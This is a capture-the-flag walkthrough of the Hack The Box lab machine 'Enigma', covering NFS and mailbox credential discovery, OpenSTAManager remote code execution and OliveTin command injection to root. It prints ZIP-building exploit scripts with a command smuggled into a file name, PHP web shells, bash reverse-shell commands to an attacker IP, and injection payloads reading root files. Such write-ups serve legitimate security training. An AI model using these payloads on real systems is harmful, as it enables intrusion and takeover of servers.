---
title: "HTB Enigma Writeup | Prom3thean"
description: "A Hack The Box Enigma walkthrough covering NFS enumeration, credential discovery through Roundcube, OpenSTAManager RCE via CVE-2025-69212 and CVE-2026-38751, lateral movement, and root privilege escalation through OliveTin CVE-2026-27626."
head:
  - - meta
    - property: og:type
      content: article
  - - meta
    - property: og:site_name
      content: Prom3thean
  - - meta
    - property: og:title
      content: "HTB Enigma Writeup | Prom3thean"
  - - meta
    - property: og:description
      content: "A walkthrough covering NFS enumeration, Roundcube credential discovery, OpenSTAManager RCE, lateral movement, and OliveTin command injection for root access."
---

# Enigma - HTB 

> Enigma is an easy difficulty Linux box on Hack The Box. It starts with credentials discovery in an onboarding document found inside an NFS share leading access to another user's mailbox.The mailbox contains credentials for OpenSTAManager instance which is vulnerable to multiple CVEs allowing us to gain a foothold on the box. Credentials discovery in config files and password cracking allows us to move laterally to another user.Locally running vulnerable OliveTin instance provides path to root.

## Recon
### Rustscan

I first ran `rustscan` and identified open ports.Then I ran `nmap` with service version scan and  script scan only for open ports.
```bash
rustscan -a 10.129.239.191
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
🌍HACK THE PLANET🌍


Open 10.129.239.191:22
Open 10.129.239.191:80
Open 10.129.239.191:110
Open 10.129.239.191:111
Open 10.129.239.191:143
Open 10.129.239.191:993
Open 10.129.239.191:995
Open 10.129.239.191:2049
Open 10.129.239.191:34873
Open 10.129.239.191:39351
Open 10.129.239.191:39773
Open 10.129.239.191:52399
Open 10.129.239.191:53691
```


### Nmap
The scan revealed multiple open TCP ports `SSH (22), HTTP(80), POP3(110) , RPC(111), IMAP(143) and NFS(2049)`.
```bash
nmap -p 22,80,110,111,143,993,995,2049,34873 -sCV 10.129.239.191      
Starting Nmap 7.92 ( https://nmap.org ) at 2026-12-23 11:32 EST
Nmap scan report for 10.129.239.191
Host is up (0.10s latency).

PORT      STATE SERVICE  VERSION
22/tcp    open  ssh      OpenSSH 9.6p1 Ubuntu 3ubuntu13.16 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 0c:4b:d2:76:ab:10:06:92:05:dc:f7:55:94:7f:18:df (ECDSA)
|_  256 2d:6d:4a:4c:ee:2e:11:b6:c8:90:e6:83:e9:df:38:b0 (ED25519)
80/tcp    open  http     nginx 1.24.0 (Ubuntu)
|_http-title: Did not follow redirect to http://enigma.htb/
|_http-server-header: nginx/1.24.0 (Ubuntu)
110/tcp   open  pop3     Dovecot pop3d
|_pop3-capabilities: STLS CAPA SASL AUTH-RESP-CODE UIDL PIPELINING TOP RESP-CODES
| ssl-cert: Subject: commonName=enigma
| Subject Alternative Name: DNS:enigma
| Not valid before: 2026-02-18T20:33:33
|_Not valid after:  2036-02-16T20:33:33
|_ssl-date: TLS randomness does not represent time
111/tcp   open  rpcbind  2-4 (RPC #100000)
| rpcinfo: 
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  3,4          111/tcp6  rpcbind
|   100000  3,4          111/udp6  rpcbind
|   100003  3,4         2049/tcp   nfs
|   100003  3,4         2049/tcp6  nfs
|   100005  1,2,3      40656/udp   mountd
|   100005  1,2,3      46239/tcp6  mountd
|   100005  1,2,3      48451/udp6  mountd
|   100005  1,2,3      53691/tcp   mountd
|   100021  1,3,4      33912/udp   nlockmgr
|   100021  1,3,4      34873/tcp   nlockmgr
|   100021  1,3,4      37283/udp6  nlockmgr
|   100021  1,3,4      44091/tcp6  nlockmgr
|   100024  1          36287/udp6  status
|   100024  1          39773/tcp   status
|   100024  1          40769/udp   status
|   100024  1          56177/tcp6  status
|   100227  3           2049/tcp   nfs_acl
|_  100227  3           2049/tcp6  nfs_acl
143/tcp   open  imap     Dovecot imapd (Ubuntu)
|_imap-capabilities: ENABLE IDLE ID post-login STARTTLS more Pre-login have listed IMAP4rev1 LITERAL+ OK LOGINDISABLEDA0001 capabilities SASL-IR LOGIN-REFERRALS
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=enigma
| Subject Alternative Name: DNS:enigma
| Not valid before: 2026-02-18T20:33:33
|_Not valid after:  2036-02-16T20:33:33
993/tcp   open  ssl/imap Dovecot imapd (Ubuntu)
|_ssl-date: TLS randomness does not represent time
|_imap-capabilities: ENABLE IDLE ID post-login more Pre-login have AUTH=PLAINA0001 IMAP4rev1 LITERAL+ listed OK capabilities SASL-IR LOGIN-REFERRALS
| ssl-cert: Subject: commonName=enigma
| Subject Alternative Name: DNS:enigma
| Not valid before: 2026-02-18T20:33:33
|_Not valid after:  2036-02-16T20:33:33
995/tcp   open  ssl/pop3 Dovecot pop3d
|_pop3-capabilities: SASL(PLAIN) CAPA USER AUTH-RESP-CODE UIDL PIPELINING TOP RESP-CODES
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=enigma
| Subject Alternative Name: DNS:enigma
| Not valid before: 2026-02-18T20:33:33
|_Not valid after:  2036-02-16T20:33:33
2049/tcp  open  nfs_acl  3 (RPC #100227)
34873/tcp open  nlockmgr 1-4 (RPC #100021)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 22.06 seconds

```

### Port 80 (HTTP)

I mapped target IP to `enigma.htb` in `/etc/hosts` file.And then visited the website running on port 80. It was just a landing page.Nothing interesting there.
```bash
echo '10.129.239.191 enigma.htb' | sudo tee -a /etc/hosts
```

![](assets/enigma/file-20261223113542503.png)

### Port 2049 (NFS)

We can use `showmount` command to list file system exported by an NFS server.
```bash
showmount -e 10.129.239.191
Export list for 10.129.239.191:
/srv/nfs/onboarding *
```

I mounted exported `/srv/nfs/onboarding` directory locally. There is a onboarding document with credentials to Webmail of Enigma Corp running on `mail001.enigma.htb` subdomain.

```bash
mkdir mnt 

sudo mount -t nfs 10.129.239.191:/srv/nfs/onboarding mnt

cd mnt            

ls    
New_Employee_Access.pdf
```

![](assets/enigma/file-20261223114341035.png)

### mail001.enigma.htb


![](assets/enigma/file-20261223114450388.png)

Using discovered kevin's credentials I logged into roundcube and came across an onboarding email from `sarah`.

![](assets/enigma/file-20261223114604741.png)

Then I tested same password to sarah and successfully logged into Sarah's mailbox.While inspecting sarah's inbox we can uncover an email from IT with another set of credentials to another virtual host `support_001.enigma.htb`.

![](assets/enigma/file-20261223114750344.png)

###  support_001.enigma.htb

The `OpenSTAManager` instance is hosted on this subdomain.Then i used discovered admin credentials to login.

![](assets/enigma/file-20261223114852830.png)



![](assets/enigma/file-20261223114926550.png)

The info page reveals that `OpenSTAManager` version 2.9.8 is running.

![](assets/enigma/file-20261223115012212.png)

A quick Google search indicates that this version of `OpenSTAManager` is affected by several critical CVEs.


## shell as www-data

### Path 01 - CVE-2025-69212

CVE-2025-69212 is a critical OS Command Injection vulnerability in OpenSTAManager <= 2.9.8 which allows an authenticated attacker to gain RCE by upload zip file containing a `.p7m` with malicious file name.You can refer [this](https://github.com/lukasz-rybak/CVE-2025-69212) github repository to read more about it and find POC.

#### step 1 : create a malicious ZIP file

```python
import zipfile

cmd = "cd files && echo '<?php system($_GET[\"c\"]); ?>' > cmd.php"
malicious_filename = f'invoice.p7m";{cmd};echo ".p7m'

with zipfile.ZipFile('exploit.zip', 'w') as zf:
    zf.writestr(malicious_filename, b"DUMMY_P7M_CONTENT")
```

#### step 2 : upload the zip file 

![](assets/enigma/file-20261224160527713.png)

![](assets/enigma/file-20261224161400513.png)

#### step 3 : RCE and Reverse Shell

```bash
curl "http://support_001.enigma.htb/files/cmd.php?c=id"  
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

```bash
curl --get "http://support_001.enigma.htb/files/cmd.php" \
  --data-urlencode "c=bash -c 'bash -i >& /dev/tcp/10.10.15.111/4444 0>&1'"
```

![](assets/enigma/file-20261224162317478.png)

We got a shell as `www-data` .

### Path 02 - CVE-2026-38751

OpenSTAManager version 2.10 and earlier contains an arbitrary file upload vulnerability in the module update functionality (modules/aggiornamenti/upload_modules.php)  [NIST NVD - CVE-2026-38751 ](https://nvd.nist.gov/vuln/detail/cve-2026-38751)

You can use [this POC ](https://github.com/b0ySie7e/OpenSTAManager-RCE-Exploit-CVE-2026-38751) to automate the exploitation process or exploit it manually using the following step.

#### step 01 - create a malicious ZIP file

```python
import zipfile

MODULE_MANIFEST = """\
name = "shell"
directory = "shell"
version = "1.0"
compatibility = "2.10"
options = ""
icon = "fa fa-bug"
parent = "Dashboard"
"""
WEBSHELL = '<?php isset($_GET["c"]) && system($_GET["c"]); ?>'

with zipfile.ZipFile('exploit.zip', "w") as zf:
    zf.writestr("shell/MODULE",    MODULE_MANIFEST)
    zf.writestr("shell/shell.php", WEBSHELL)
```

#### step 2 : upload the malicious module

![](assets/enigma/file-20261224171407534.png)

#### step 3 : RCE and Reverse Shell 

```bash
curl "http://support_001.enigma.htb/modules/shell/shell.php?c=id"                                         
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

```bash
curl --get "http://support_001.enigma.htb/modules/shell/shell.php?c=id" \
> --data-urlencode "c=bash -c 'bash -i >& /dev/tcp/10.10.15.111/4444 0>&1'"
```

![](assets/enigma/file-20261224172133987.png)

The exploitation process for both `CVE-2025-69212` and `CVE-2026-38751` are quite similar as both involving crafting a malicious ZIP file and uploading it to get remote code execution. However the vulnerabilities affect different components of `OpenSTAManager` and exploit different weaknesses.

## Lateral Movement 

We can retrieve database credentials from `OpenSTAManager` config file. 
```bash
www-data@enigma:~/html/openstamanager$ cat config.inc.php
<?php

$db_host = 'localhost';
$db_username = 'brollin';
$db_password = 'REDACTED';
$db_name = 'openstamanager';
```

```bash
www-data@enigma:~$ mysql -u brollin -p
Enter password: 


mysql> show databases;
+--------------------+
| Database           |
+--------------------+
| information_schema |
| openstamanager     |
| performance_schema |
+--------------------+


mysql> use openstamanager;

mysql> show tables;
+---------------------------------+
| Tables_in_openstamanager        |
+---------------------------------+
| an_anagrafiche                  |
| an_anagrafiche_agenti           |
<SNIP>                           
| zz_users                        |
<SNIP>
+---------------------------------+

```

Two user account are configured in `OpenSTAManager` . We can obtain their password hashes from `zz_users` database table.
```bash
mysql> select username,password from zz_users;
+----------+--------------------------------------------------------------+
| username | password                                                     |
+----------+--------------------------------------------------------------+
| admin    | $2y$10$rTJVUNyGGKPlhw2cFdf5AeDHVMhnIChddcHx2XxVLMQS2KsuSz4Pu |
| haris    | $2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC |
+----------+--------------------------------------------------------------+
2 rows in set (0.00 sec)

```

Then i copied haris user's hash to my attack machine and cracked it with hashcat.
```bash
hashcat -m 3200 hash.txt /usr/share/wordlists/rockyou.txt --show
$2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC:<REDACTED>
```

```bash
www-data@enigma:~$ cat /etc/passwd | grep sh$
root:x:0:0:root:/root:/bin/bash
haris:x:1000:1000:,,,:/home/haris:/bin/bash
```

There is also local user names harisl. I successfully authenticated as haris using cracked password , confirming a password reuse.  

```bash
www-data@enigma:~$ su haris
Password: 
haris@enigma:/var/www$ cd
haris@enigma:~$ ls
mail  user.txt
haris@enigma:~$ cat user.txt 
<REDACTED>
```

## Privilege Escalation 


![](assets/enigma/file-20261224180235075.png)

The `ss -tlpn` output revels that a service is listening in port 1337 locally.After inspecting `/opt` , I identified the service is `OliveTin`. The `config.yaml` file revels that

```bash
haris@enigma:/opt/OliveTin/OliveTin-linux-amd64$ ls
config.yaml  Dockerfile  LICENSE  OliveTin  README.md  var  webui
```

Because the service is only accessible internally i generated a ssh key pair and placed public key to Hairs's `authorized_keys`, forwarded port 1337 using SSH local port forwarding.
```bash
ssh-keygen -f enigma
```

```bash
haris@enigma:~$ mkdir -p .ssh
haris@enigma:~$ cd .ssh/
haris@enigma:~/.ssh$ echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIPHX3qb9eok70luDRZJq7BV/HUMZkB25ZjIDkTQRH5d1 prom3thean@fedora' > authorized_keys
```

```bash
ssh -L 1337:127.0.0.1:1337 haris@10.129.239.191 -i enigma
```

Then i visited `127.0.0.1:1337` on the browser , `OliveTin 3000.10.0` version running.

![](assets/enigma/file-20261223130649597.png)

We can play around these action and inspect `config.yaml` file to understant what ech actions does.

```bash
 cat config.yaml | grep -Ev '#'
actions:

  - title: Run backup script
    shell: /opt/backupScript.sh
    shellAfterCompleted: "apprise -t 'Notification: Backup script completed' -b 'The backup script completed with code {{ exitCode}}. The log is: \n {{ output }} '"
    maxConcurrent: 1
    timeout: 10
    icon: backup
    popupOnStart: execution-dialog



 - title: Ping host  
   id: ping_host  
   shell: ping {{ host }} -c {{ count }}  
   icon: ping  
   timeout: 100  
   popupOnStart: execution-dialog-stdout-only  
   arguments:  
     - nssh-keygen -f enigmaame: host  
       title: Host  
       type: ascii_identifier  
       default: example.com  
       description: The host that you want to ping  
  
     - name: count  
       title: Count  
       type: int  
       default: 3  
       description: How many times to do you want to ping?


```

### CVE-2026-27626

However googling `OliveTin` version number revels it is affected by `CVE-2026-27626` which is a OS command injection due to insufficient input validation in password type fields.  

[Github Advisory](https://github.com/advisories/GHSA-49gm-hh7w-wfvf)

![](assets/enigma/file-20261226020403958.png)

Backup Database action includes a password input field. We can use `'; id; echo '` this kind of payload and achieve `RCE` as root. 

![](assets/enigma/file-20261226020457167.png)


We can grab root flag `'; cat /root/root.txt; echo '` .
